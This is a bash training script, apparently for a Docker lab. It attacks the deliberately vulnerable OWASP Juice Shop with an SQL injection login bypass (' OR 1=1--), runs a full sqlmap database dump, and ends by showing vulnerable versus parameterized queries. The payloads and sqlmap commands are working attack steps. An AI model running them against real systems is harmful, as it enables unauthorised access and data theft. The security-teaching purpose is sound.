#!/usr/bin/env bash
# SQL Injection — OWASP A03
# docker exec -it lab-kali bash -c "bash /opt/scripts/sqli-exercise.sh"
TARGET="${TARGET_URL:-http://juiceshop:3000}"
OUT="/opt/deliverables/sqli"; mkdir -p "$OUT"
echo "═══ SQL Injection — OWASP A03 ═══"

echo "── Nível 1: Authentication Bypass ──"
BYPASS=$(curl -s -X POST "$TARGET/rest/user/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"'"'"' OR 1=1--","password":"qualquer"}')
echo "$BYPASS" | python3 -m json.tool 2>/dev/null | head -20
echo "$BYPASS" > "$OUT/bypass.json"
TOKEN=$(echo "$BYPASS" | python3 -c "import sys,json; print(json.load(sys.stdin).get('authentication',{}).get('token','FALHOU'))" 2>/dev/null)
[[ "$TOKEN" != "FALHOU" ]] && echo "  ✅ BYPASS OK — token: ${TOKEN:0:30}..." || echo "  ❌ Bypass falhou"

echo ""
echo "── Nível 2: SQLMap automatizado ──"
sqlmap -u "$TARGET/rest/products/search?q=apple" \
  --batch --level=3 --risk=2 --technique=BEU --dbms=sqlite \
  --dump-all --output-dir="$OUT/sqlmap" 2>&1 \
  | grep -E "(parameter|injection|payload|Database|Table|dumping|entries)" \
  | tee "$OUT/sqlmap-summary.txt"

echo ""
echo "── Nível 3: Por que é vulnerável? ──"
cat << 'CODE'
  VULNERÁVEL (Juice Shop):
    db.sequelize.query(`SELECT * FROM Users WHERE email = '${email}'`)

  Payload: ' OR 1=1--
  Query:   SELECT * FROM Users WHERE email = '' OR 1=1-- AND password = '...'
           ^^^^^^^^ sempre TRUE ^^^^^^^^

  CORRETO — PreparedStatement:
    db.sequelize.query('SELECT * FROM Users WHERE email = ?', {replacements:[email]})

  Java/Spring Boot (Millenium):
    // ❌ jdbcTemplate.query("... WHERE email = '" + email + "'");
    // ✅ jdbcTemplate.query("... WHERE email = ?", new Object[]{email});
CODE
echo "═══ Resultados em: $OUT/ ═══"
